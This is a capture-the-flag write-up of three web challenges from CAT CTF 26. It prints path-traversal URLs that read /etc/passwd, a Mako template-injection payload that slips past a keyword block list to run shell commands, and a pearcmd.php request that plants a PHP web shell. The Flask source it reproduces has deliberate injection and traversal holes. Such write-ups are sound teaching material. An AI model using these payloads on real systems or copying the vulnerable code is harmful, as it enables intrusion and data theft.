---
title: "CAT CTF 26 — Entry Level — WEB — writeup"
author: "0x7yl3r"
date: 2026-03-24T12:00:00+02:00
categories: [Writeups, CTF, Web]
tags: [LFI, SSTI, Mako, PHP, Burp-Suite]
canonical_url: "https://mrdurdeneg.medium.com/cat-ctf-26-entry-level-web-writeup-ee5e050e818e"
draft: false
summary: "Writeups for the entry-level web challenges from CAT CTF 26, covering LFI-to-SSTI chains, HTTP method manipulation, and PHP exploitation with pearcmd.php."
ShowToc: true
---

By 0x7yl3r · March 24, 2026 · [Original Medium article](https://mrdurdeneg.medium.com/cat-ctf-26-entry-level-web-writeup-ee5e050e818e)

![Article image 01](/images/cat-ctf-26/image-01.webp)

Hey guys this a writeup for the web challenges that i solved

## Admin Jokes — LFI chained with SSTI {#section-1}

![Article image 02](/images/cat-ctf-26/image-02.webp)

when i opened the challenge it show a normal admin portal with some jokes

![Article image 03](/images/cat-ctf-26/image-03.webp)

lets discover those jokes :)

![Article image 04](/images/cat-ctf-26/image-04.webp)

okay lets close it again 🤐…. i mean lets discover the ‘*joke*’ parameter

i make it *joke=0*

![Article image 05](/images/cat-ctf-26/image-05.png)

hmmmm lets try something  
(the challenge updated this and remove the error message it was unintended)

```text
http://167.99.34.2:5008/jokes?joke=../../../../../../etc/passwd
```

![Article image 06](/images/cat-ctf-26/image-06.png)

now we got there, lets figure out the flag

```text
http://167.99.34.2:5008/jokes?joke=../../../../../../flag.txt
```

![Article image 07](/images/cat-ctf-26/image-07.png)

```text
CATF{Fake_Flag_Try_Harder_Buddy}
```

i got the flag 🤩 but don’t rush its a fake flag :(

lets go through /app

```text
http://167.99.34.2:5008/jokes?joke=../../../../../../app/
```

![Article image 08](/images/cat-ctf-26/image-08.png)

```python
Joke
from flask import Flask, abort, request, send_from_directory
from mako.template import Template
import os

app = Flask(__name__)

BLACKLIST = ["os", "system", "eval", "popen", "subprocess"]
JOKES_DIR = os.path.join(app.root_path, "public/content/data/jokes")


@app.errorhandler(404)
def not_found(_error):
    return "Not Found", 404


@app.route("/")
def index():
    return """      
            
Welcome
            
Admin Jokes Portal
            
Your daily dose of sysadmin humor!
            
View Joke #1

    """


@app.route("/jokes")
def jokes():
    joke_id = request.args.get("joke", "1")
    
    try:
        # LFI vulnerability - no path sanitization
        # Support both "1" and "joke1.txt" formats for normal jokes
        if joke_id.isdigit():
            joke_id = f"joke{joke_id}.txt"
        
        # Vulnerable: direct path concatenation from jokes directory
        # This allows ../../../ traversal attacks
        file_path = f"{JOKES_DIR}/{joke_id}"
        
        if os.path.isdir(file_path):
          files = os.listdir(file_path)
          files.sort()
          html = ""
          html += "
Directory Listing
"
          listing_root = joke_id.rstrip("/")
          for f in files:
            next_path = f"{listing_root}/{f}" if listing_root else f
            if os.path.isdir(os.path.join(file_path, f)):
              html += f'{f}/\n'
            else:
              html += f'{f}\n'
          html += "
"
          return html

        with open(file_path, 'r') as f:
          content = f.read()
        
        return f"""   
Joke

              
{content}

              
Back to Home


    """
    except FileNotFoundError:
        abort(404)
    except PermissionError:
        abort(403)
    except OSError:
        abort(404)
    except Exception:
        abort(500)


@app.route("/admin/profile")
def admin_profile():
    name = request.args.get("name", "Admin")
    lowered = name.lower()
    
    if any(token in lowered for token in BLACKLIST):
        return "Blocked by security filter.", 403

    template = Template(f"
Admin Profile
Welcome, {name}

")
    return template.render()


@app.route("/system/")
@app.route("/system")
def system_index():
    try:
        system_dir = "/system"
        files = os.listdir(system_dir)
        files.sort()
        html = ""
        html += "
Index of /system/
"
        for f in files:
            if os.path.isdir(os.path.join(system_dir, f)):
                html += f'{f}/\n'
            else:
                html += f'{f}\n'
        html += "
"
        return html
    except Exception as e:
        return f"Error: {str(e)}", 500


@app.route("/system/")
def system_file(filename):
    return send_from_directory("/system", filename, mimetype="text/plain")


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
```

> we can see the endpoint clearly \`@app.route(“/admin/profile”)\`

and we see the `system `directory

```text
http://167.99.34.2:5008/jokes?joke=../../../../../../system/app.py
```

we got it without rendering

```python
Joke
"""
Admin Profile Preview Module

This module handles admin profile previews with Mako templates.
Security: Input validation applied before template rendering.

Note: Some dangerous functions are filtered for security.
"""

from flask import request, Response
from mako.template import Template


def render_profile(name):
    """
    Renders admin profile using Mako template engine.
    
    Security measures:
    - Input sanitization applied
    - Blacklist filter for dangerous keywords
    - Direct template rendering (fast performance)
    
    Known filtered terms include things like:
    - System-level operations
    - Code evaluation functions  
    - Module import mechanisms
    - Process execution calls
    """
    
    # Security filter applied here
    lowered = name.lower()
    
    # Filter implementation (exact terms not shown for security)
    # ... blacklist checking logic ...
    
    template = Template(f"
Admin Profile
Welcome, {name}

")
    return template.render()


# Exposed endpoint:
# GET /admin/profile?name=
```

![Article image 09](/images/cat-ctf-26/image-09.png)

hmmmmmmmmmmm wb 7\*7

![Article image 10](/images/cat-ctf-26/image-10.png)

in the code we see  
 `BLACKLIST = [“os”, “system”, “eval”, “popen”, “subprocess”]`

we should escape it   
 we can construct strings to avoid matching the blacklist

`__import__(‘o’ + ‘s’)`

```text
${__import__('o'+'s').__dict__['pop'+'en']('ls -la /').read()}
```

![Article image 11](/images/cat-ctf-26/image-11.png)

```text
${__import__('o'+'s').__dict__['pop'+'en']('/readflagbinary').read()}
```

![Article image 12](/images/cat-ctf-26/image-12.png)

finally `CATF{Mak0_LF1_2_SSTI_Adm1n_J0k3s_Pwn3d_9f4e2b7c}`

## Headache — it’s all about the challenge name {#section-2}

![Article image 13](/images/cat-ctf-26/image-13.png)

we have two endpoints `Get Flag` and `Admin Portal`

`get flag`

```text
http://167.99.34.2:5000/api/flag
```

![Article image 14](/images/cat-ctf-26/image-14.png)

back to `admin portal`

![Article image 15](/images/cat-ctf-26/image-15.png)

whatever i try it gives `Invalid session context.`

![Article image 16](/images/cat-ctf-26/image-16.png)

back again to `get flag`  
i used burp suite to see the request

![Article image 17](/images/cat-ctf-26/image-17.png)

lets see `options`

![Article image 18](/images/cat-ctf-26/image-18.png)

head ????? like headache?????? okayyy

![Article image 19](/images/cat-ctf-26/image-19.png)

```text
CATF{M4Yb3_Us1ng_y0ur_H34D_1S_us3full}
```

## I love PHP — not really {#section-3}

PHP is a weird way to spell RCE

a good hint

![Article image 20](/images/cat-ctf-26/image-20.png)

it clearly show that there a parameter named `file` and take `file://` LFI

```text
http://167.99.34.2:8888/?file=file:///etc/passwd
```

![Article image 21](/images/cat-ctf-26/image-21.png)

lets show flag now

```text
http://167.99.34.2:8888/?file=file:///flag.php
```

![Article image 22](/images/cat-ctf-26/image-22.png)

i tried to show the web file it self

```text
http://167.99.34.2:8888/?file=file:///var/www/html/index.php
```

![Article image 23](/images/cat-ctf-26/image-23.png)

i keep trying some files but it keeps gimme warning

did u know we can get RCE from LFI using `pearcmd.php` file ?

```text
/usr/local/lib/php/pearcmd.php
```

```text
?file=/path/to/pearcmd.php&+config-create+/<?=system($_GET[1]);?>+/tmp/anyname.php
```

i try this

```text
http://167.99.34.2:8888/?+config-create+/&file=file:///usr/local/lib/php/pearcmd.php&/<?=system($_GET[2]);?>+/tmp/tyler.php
```

![Article image 24](/images/cat-ctf-26/image-24.png)

it successfully created the file buuuuut

```text
/%3C?=system($_GET[1]);?%3E/
```

its url decoded so we can’t run the commands

lets try send it through burp suite

```http
GET /?+config-create+/&file=file:///usr/local/lib/php/pearcmd.php&/<?=system($_GET[1]);?>+/tmp/ox7yl3r.php HTTP/1.1
Host: 167.99.34.2:8888
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8
Sec-GPC: 1
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
```

![Article image 25](/images/cat-ctf-26/image-25.png)

see it went right

```php
<?=system($_GET[1]);?>
```

lets open the file we created

```text
http://167.99.34.2:8888/?file=file:///tmp/ox7yl3r.php
```

![Article image 26](/images/cat-ctf-26/image-26.png)

it asked for the second parameter `1` in the `<?=system($_GET[1]);?>`

```text
http://167.99.34.2:8888/?file=file:///tmp/ox7yl3r.php&1=id
```

![Article image 27](/images/cat-ctf-26/image-27.png)

okay we got there

lets see what in the root dir

```text
http://167.99.34.2:8888/?file=file:///tmp/ox7yl3r.php&1=ls+-la+/
```

![Article image 28](/images/cat-ctf-26/image-28.png)

```text
/readflag
```

```text
http://167.99.34.2:8888/?file=file:///tmp/ox7yl3r.php&1=/readflag
```

![Article image 29](/images/cat-ctf-26/image-29.png)

```text
CATF{TH3_M05T_TH1NG_1_L0V3_AB0UT_PHP_15_TH4T_H0W3V3R_SM4LL_TH3_C0D3_15_Y0U_C4N_ALW4Y5_G3T_4N_RCE}
```
